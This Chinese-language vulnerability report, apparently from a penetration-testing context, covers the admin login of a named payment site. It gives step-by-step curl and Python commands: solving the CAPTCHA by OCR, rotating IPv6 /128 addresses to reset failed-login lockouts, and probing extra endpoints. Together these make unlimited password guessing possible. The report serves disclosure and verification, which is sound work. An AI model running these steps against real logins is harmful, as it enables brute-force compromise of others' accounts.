# 易支付类后台 /admin/login.php：图形验证码可程序化通过 + IPv6 /128 轮换重置锁定

## 一、结论

`pay.ai-airdrop.com` 后台登录（`/admin/login.php?act=login`）的防护组合存在两处可同时利用的缺陷：

1. **图形验证码可程序化识别**：`GET /admin/code.php?r=<rand>` 返回 `image/png` 130×50 + `Set-Cookie: PHPSESSID=...`；`ddddocr 1.6.1` 识别 4 字符后提交，**6 次采样中 4 次被服务端接受**，返回 `{"code":-1,"msg":"用户名或密码错误，你还可以尝试N次","vcode":1}`；负数对照（空 / `0000` / `zzzz`）返回「验证码错误」，证明是服务端真实校验而非前端摆设。
2. **失败锁定只按源 IP 记账**：连续 5 次失败触发锁定并**泄露锁文件路径 `@login.lock`**；但用 `curl -6 --interface <IPv6>` 轮换 **15 个不同 /128** 时，每次配额都复位；锁定本身约 **70–90 s 自动过期**。

组合效果：单机即可无限速在线验证后台口令（30 组站点相关弱口令实测全阴，未命中不等于防护有效）。

**附带暴露面**：`code[]=1` → HTTP 500（数组型入参未处理）；找回密码弹窗引导用户「去 phpMyAdmin 读 `pay_config`」；`/.git/backup/config` → nginx 403（存在但被拒）。

## 二、前置条件

- 目标 HTTPS 可达（本例 Cloudflare 前置，但后台路径直连可达）；
- 零账号 / 零 Cookie；
- `python3` + `ddddocr 1.6.1`（`pip install ddddocr`）；
- 本机持有可自由配址的 IPv6 前缀（本例 /48），用于 `/128` 轮换；
- **必须直连**：`curl --noproxy '*'`（走平台的 mitm 代理会改写响应/破坏会话，导致全阴性假结论）。

## 三、复现步骤

### 1) 取验证码（同一会话）

```bash
T='https://<host>'
curl -sS --noproxy '*' -c jar.txt -D hdr.txt \
  -o cap.png "$T/admin/code.php?r=$(date +%s%N)"
file cap.png        # 期望 PNG，130 x 50
grep -i '^set-cookie' hdr.txt   # 期望 PHPSESSID=...
```

### 2) ddddocr 识别 + 单次提交

```bash
python3 - <<'PY'
import ddddocr
print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))
PY
```

```bash
T='https://<host>'; CODE='<上一步识别结果>'
curl -sS --noproxy '*' -b jar.txt -c jar.txt -X POST "$T/admin/login.php?act=login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'username=admin' --data-urlencode 'password=zz_wrong_pw' \
  --data-urlencode "code=$CODE" --data-urlencode 'enc=0'
```

判据：
- 验证码**被接受** → `{"code":-1,"msg":"用户名或密码错误，你还可以尝试N次","vcode":1}`（`vcode:1` 表示验证码已过、进入口令判定）；
- 验证码**被拒** → `{"code":-1,"msg":"验证码错误",...}`。
- 每轮必须重新取图（challenge 一次性），不要复用 `cap.png`。

### 3) 负数对照（证明服务端真校验）

用空值、`0000`、`zzzz` 各发一次（同一会话新取图后直接提交错误码）：应全部返回「验证码错误」，与上一步的「用户名或密码错误」区分。

### 4) 触发锁定并读取锁文件路径

同一源 IP 连续 5 次失败 → 返回锁定文案，其中直接出现 `@login.lock`（内部锁文件路径泄露）。记录首次触发所需次数与提示原文。

### 5) IPv6 /128 轮换重置配额

```bash
T='https://<host>'
for i in $(seq 1 15); do
  IFACE="2a01:e5c0:290e:0:aaaa::1$(printf '%02x' $i)"
  # 需先确保该地址已配置在本机网卡（ip -6 addr add $IFACE/64 dev eth0）
  curl -sS -6 --interface "$IFACE" --noproxy '*' -c jar$i.txt -o /dev/null \
       "$T/admin/code.php?r=$(date +%s%N)"
  echo "$IFACE $(wc -c < jar$i.txt)"
done
```

实测量级：15 个不同 /128 每次都能重新获得完整尝试配额（锁定不复用）；锁定本身 70–90 s 自动过期。
> 注意：不要并发、不要高密度轰炸；本条的目的是证明「锁定可被源地址轮换绕过」，不是做口令爆破。

### 6) 附带面（只读，勿越界）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST \
  "$T/admin/login.php?act=login" --data 'code[]=1'      # 期望 500
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$T/.git/backup/config"   # 期望 403
```

## 四、判据清单

1. `code.php` 返回 `image/png` + 130×50 + `PHPSESSID`（会话绑定）；
2. ddddocr 识别结果被服务端接受（返回「用户名或密码错误」而非「验证码错误」），多次采样成功率显著高于随机；
3. 负数对照全部「验证码错误」→ 服务端真校验；
4. 5 次失败触发锁定，且提示中泄露 `@login.lock`；
5. 换 IPv6 /128 后配额复位（连续 15 个不同 /128 均可重新尝试）；
6. 锁定 70–90 s 自动过期。

## 五、常见失败原因

- **不复用会话**：验证码与 `PHPSESSID` 绑定，换 Cookie 或换图后提交旧码必失败；`-c/-b` 必须成对使用。
- **不重新取图**：challenge 一次性，第二次提交同一码必报「验证码错误」，会被误判为「OCR 不准」。
- **走代理**：mitm 代理会改写图片/会话，导致 OCR 全错或 Cookie 丢失 → 假阴性。
- **识别率误判**：OCR 不是 100%；用「被接受/被拒」的回显分流统计（本例 4/6），不要以单次失败定论。
- **锁定时长误判**：锁定 70–90 s 自动过期，若在锁定期内换 IPv6 仍失败，先确认新地址真的生效（`ip -6 addr`，且 curl 未回落到 IPv4——必须 `-6`）。
- **IPv6 未配置**：`--interface` 指定的地址必须已在本机网卡；否则 curl 会直接报错或用默认源地址，配额不会复位。
- **把 500 当漏洞**：`code[]=1` 的 500 只是入参类型未处理，不构成 RCE/越权，仅作指纹与健壮性证据。

## 六、影响边界

坐实：后台登录图形验证码可程序化通过 + 失败锁定仅按源 IP 记账，可被 IPv6 /128 轮换完全绕过（在线口令验证面无限速）。
不坐实：未命中任何口令、未取得后台会话、未读取任何后台数据；口令尝试严格限制在 30 组站点相关弱口令、单入口 ≤5 分钟。